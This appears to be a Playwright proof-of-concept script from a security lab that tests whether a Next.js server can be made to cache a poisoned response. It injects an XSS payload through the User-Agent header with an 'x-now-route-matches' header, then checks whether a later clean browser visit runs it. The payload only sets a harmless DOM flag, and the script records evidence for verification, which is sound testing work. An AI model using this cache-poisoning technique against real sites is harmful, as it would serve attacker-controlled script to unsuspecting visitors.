import { createHash } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { chromium, request } from '@playwright/test';

const baseUrl = process.env.BASE_URL || 'http://victim:3000';
const nextVersion = process.env.NEXT_VERSION || 'unknown';
const evidenceDirectory = resolve(process.env.EVIDENCE_DIR || `/evidence/xss-browser-${nextVersion}`);
const maxAttempts = Number(process.env.MAX_ATTEMPTS || 5);
const payload = '<img src=x onerror="document.documentElement.dataset.lab07Xss=\'executed\'">';

async function responseRecord(response) {
    const body = await response.text();
    return {
        status: response.status(),
        contentType: response.headers()['content-type'] || null,
        cacheControl: response.headers()['cache-control'] || null,
        nextjsCache: response.headers()['x-nextjs-cache'] || null,
        digest: createHash('sha256').update(body).digest('hex'),
        body
    };
}

function extractRenderId(body) {
    const htmlMatch = body.match(/<dd id="render-id">([^<]+)<\/dd>/);
    if (htmlMatch) return htmlMatch[1];

    try {
        return JSON.parse(body)?.pageProps?.renderId ?? null;
    } catch {
        return null;
    }
}

function publicRecord(record) {
    return {
        ...record,
        body: undefined,
        renderId: extractRenderId(record.body),
        containsPayload: record.body.includes(payload)
    };
}

async function runAttempt(attempt, browser) {
    const api = await request.newContext({ baseURL: baseUrl });
    const page = await browser.newPage();
    const network = [];

    page.on('response', async (response) => {
        if (response.url() === `${baseUrl}/xss`) {
            network.push({
                url: response.url(),
                status: response.status(),
                headers: response.headers()
            });
        }
    });

    try {
        const baseline = await responseRecord(await api.get('/xss', {
            headers: { 'user-agent': 'LAB07-XSS-BROWSER-BASELINE' }
        }));
        const poison = await responseRecord(await api.get('/xss', {
            headers: {
                'x-now-route-matches': '1',
                'user-agent': payload
            }
        }));

        const pageResponse = await page.goto(`${baseUrl}/xss`, {
            waitUntil: 'domcontentloaded',
            timeout: 10_000
        });
        if (!pageResponse) {
            throw new Error('Browser navigation did not return a response');
        }

        const victim = await responseRecord(pageResponse);
        await page.waitForTimeout(250);
        const domFlag = await page.evaluate(() => document.documentElement.dataset.lab07Xss || null);
        const screenshotPath = join(evidenceDirectory, `attempt-${attempt}-victim.png`);
        await page.screenshot({ path: screenshotPath, fullPage: true });

        const poisonRenderId = extractRenderId(poison.body);
        const victimRenderId = extractRenderId(victim.body);
        const replayedHtml = Boolean(
            poison.body.includes(payload) &&
            victim.body.includes(payload) &&
            poisonRenderId &&
            poisonRenderId === victimRenderId &&
            poison.digest === victim.digest &&
            victim.contentType?.includes('text/html')
        );

        return {
            attempt,
            passed: replayedHtml && domFlag === 'executed',
            domFlag,
            replayedHtml,
            screenshot: screenshotPath,
            network,
            baseline: publicRecord(baseline),
            poison: publicRecord(poison),
            victim: publicRecord(victim)
        };
    } finally {
        await page.close();
        await api.dispose();
    }
}

await mkdir(evidenceDirectory, { recursive: true });

const browser = await chromium.launch();
const attempts = [];

try {
    for (let attempt = 1; attempt <= maxAttempts; attempt += 1) {
        const result = await runAttempt(attempt, browser);
        attempts.push(result);
        if (result.passed) break;
    }
} finally {
    await browser.close();
}

const passedAttempt = attempts.find((attempt) => attempt.passed) || null;
const summary = {
    baseUrl,
    nextVersion,
    runnerNodeVersion: process.version,
    playwrightVersion: '1.61.1',
    image: 'mcr.microsoft.com/playwright:v1.61.1-noble',
    timestamp: new Date().toISOString(),
    payload,
    maxAttempts,
    branch: passedAttempt ? 'A' : 'B',
    browserExecuted: Boolean(passedAttempt),
    domFlag: passedAttempt?.domFlag || attempts.at(-1)?.domFlag || null,
    attempts
};

await writeFile(join(evidenceDirectory, 'summary.json'), `${JSON.stringify(summary, null, 2)}\n`);
console.log(JSON.stringify(summary, null, 2));

if (!summary.browserExecuted) {
    console.error('xss-browser FAIL: replayed HTML did not execute in the browser; see summary.json for negative evidence.');
    process.exit(1);
}

console.log('xss-browser PASS: clean browser request replayed attacker-controlled HTML and set DOM flag.');
